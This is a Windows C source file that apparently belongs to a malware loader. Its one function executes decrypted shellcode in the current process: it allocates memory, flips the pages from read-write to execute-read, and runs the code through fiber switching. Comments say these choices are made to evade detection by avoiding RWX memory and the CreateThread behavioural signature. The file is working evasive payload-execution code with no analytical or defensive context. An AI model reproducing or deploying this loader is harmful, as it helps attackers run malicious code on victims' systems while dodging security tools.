/**
 * shellcode_stub.c — Shellcode execution (local, fiber-based)
 *
 * Allocates RW memory, copies decrypted payload, flips to RX,
 * and executes via fiber switching (no CreateThread).
 */

#include <windows.h>
#include <stdint.h>
#include <string.h>

#include "api_resolve.h"

/**
 * Execute raw shellcode in the current process via fiber.
 * sc_data: pointer to decrypted shellcode bytes
 * sc_len:  length of the shellcode
 * Returns 0 on success, -1 on failure.
 */
int shellcode_execute(const uint8_t *sc_data, uint32_t sc_len) {
    if (!sc_data || sc_len == 0) return -1;

    /* Allocate RW memory */
    LPVOID mem = g_api.pVirtualAlloc(NULL, sc_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mem) return -1;

    /* Copy shellcode */
    memcpy(mem, sc_data, sc_len);

    /* Flip to RX (no RWX — avoid easy detection) */
    DWORD old_protect;
    if (!g_api.pVirtualProtect(mem, sc_len, PAGE_EXECUTE_READ, &old_protect)) {
        g_api.pVirtualFree(mem, 0, MEM_RELEASE);
        return -1;
    }

    /* Execute via fiber — avoids CreateThread behavioral signature */
    LPVOID main_fiber = g_api.pConvertThreadToFiber(NULL);
    if (!main_fiber) {
        main_fiber = GetCurrentFiber();
    }

    LPVOID sc_fiber = g_api.pCreateFiber(0, (LPFIBER_START_ROUTINE)mem, NULL);
    if (!sc_fiber) {
        g_api.pVirtualFree(mem, 0, MEM_RELEASE);
        return -1;
    }

    g_api.pSwitchToFiber(sc_fiber);

    /* Control returns here after shellcode completes */
    g_api.pDeleteFiber(sc_fiber);

    /* Clean up */
    g_api.pVirtualFree(mem, 0, MEM_RELEASE);

    return 0;
}
